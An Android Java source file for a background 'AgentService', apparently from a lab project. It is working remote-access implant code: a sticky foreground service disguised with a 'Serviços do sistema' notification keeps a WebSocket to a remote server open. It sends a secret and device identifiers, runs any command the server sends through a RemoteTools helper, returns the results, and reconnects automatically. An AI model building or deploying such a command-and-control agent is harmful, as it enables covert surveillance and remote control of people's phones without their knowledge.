package br.lab.permissoes;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.Settings;

import org.json.JSONObject;

import java.util.concurrent.TimeUnit;

import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.Response;
import okhttp3.WebSocket;
import okhttp3.WebSocketListener;

public class AgentService extends Service {

    private static final String CHANNEL_ID = "system_service";
    private static final int NOTIFICATION_ID = 7001;

    private final Handler handler = new Handler(Looper.getMainLooper());
    private OkHttpClient client;
    private WebSocket socket;
    private RemoteTools tools;

    private boolean running;
    private int reconnectAttempts;

    private final Runnable reconnectRunnable = this::connect;

    public static void start(Context context) {
        Intent intent = new Intent(context, AgentService.class);

        if (Build.VERSION.SDK_INT >= 26) {
            context.startForegroundService(intent);
        } else {
            context.startService(intent);
        }
    }

    @Override
    public void onCreate() {
        super.onCreate();

        tools = new RemoteTools(this);

        client = new OkHttpClient.Builder()
                .pingInterval(20, TimeUnit.SECONDS)
                .readTimeout(0, TimeUnit.MILLISECONDS)
                .retryOnConnectionFailure(true)
                .build();

        createNotificationChannel();
        startForeground(NOTIFICATION_ID, notification());

        running = true;
        connect();
    }

    private void connect() {
        if (!running) return;

        closeSocket();

        Request request = new Request.Builder()
                .url(RemoteConfig.SERVER_URL)
                .build();

        socket = client.newWebSocket(request, new WebSocketListener() {
            @Override
            public void onOpen(WebSocket webSocket, Response response) {
                reconnectAttempts = 0;
                sendHello();
            }

            @Override
            public void onMessage(WebSocket webSocket, String text) {
                handleCommand(text);
            }

            @Override
            public void onFailure(
                    WebSocket webSocket,
                    Throwable throwable,
                    Response response
            ) {
                scheduleReconnect();
            }

            @Override
            public void onClosed(WebSocket webSocket, int code, String reason) {
                scheduleReconnect();
            }
        });
    }

    private void sendHello() {
        try {
            JSONObject json = new JSONObject();
            json.put("type", "hello");
            json.put("secret", RemoteConfig.SECRET);
            json.put("deviceId", deviceId());
            json.put("model", Build.MANUFACTURER + " " + Build.MODEL);
            json.put("android", Build.VERSION.RELEASE);
            json.put("sdk", Build.VERSION.SDK_INT);
            send(json);
        } catch (Exception ignored) {}
    }

    private void handleCommand(String text) {
        new Thread(() -> {
            String id = "";

            try {
                JSONObject command = new JSONObject(text);
                id = command.optString("id");
                String name = command.optString("command");

                JSONObject result = tools.execute(command);

                JSONObject response = new JSONObject();
                response.put("id", id);
                response.put("ok", true);
                response.put("command", name);
                response.put("result", result);
                send(response);
            } catch (Exception e) {
                try {
                    JSONObject response = new JSONObject();
                    response.put("id", id);
                    response.put("ok", false);
                    response.put("error", String.valueOf(e.getMessage()));
                    send(response);
                } catch (Exception ignored) {}
            }
        }).start();
    }

    private void send(JSONObject json) {
        WebSocket current = socket;
        if (current != null) {
            current.send(json.toString());
        }
    }

    private String deviceId() {
        String id = Settings.Secure.getString(
                getContentResolver(),
                Settings.Secure.ANDROID_ID
        );

        return id == null ? "unknown-device" : id;
    }

    private void scheduleReconnect() {
        if (!running) return;

        handler.removeCallbacks(reconnectRunnable);

        reconnectAttempts++;
        long seconds = Math.min(60, 1L << Math.min(reconnectAttempts, 6));

        handler.postDelayed(reconnectRunnable, seconds * 1000L);
    }

    private Notification notification() {
        Notification.Builder builder;

        if (Build.VERSION.SDK_INT >= 26) {
            builder = new Notification.Builder(this, CHANNEL_ID);
        } else {
            builder = new Notification.Builder(this);
        }

        return builder
                .setContentTitle("Serviços do sistema")
                .setContentText("Serviço em execução")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setOngoing(true)
                .build();
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT < 26) return;

        NotificationChannel channel = new NotificationChannel(
                CHANNEL_ID,
                "Serviços do sistema",
                NotificationManager.IMPORTANCE_LOW
        );

        NotificationManager manager =
                getSystemService(NotificationManager.class);

        if (manager != null) {
            manager.createNotificationChannel(channel);
        }
    }

    private void closeSocket() {
        if (socket != null) {
            try {
                socket.close(1000, "reconnect");
            } catch (Exception ignored) {}
            socket = null;
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        running = false;
        handler.removeCallbacksAndMessages(null);
        closeSocket();

        if (client != null) {
            client.dispatcher().executorService().shutdown();
        }

        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
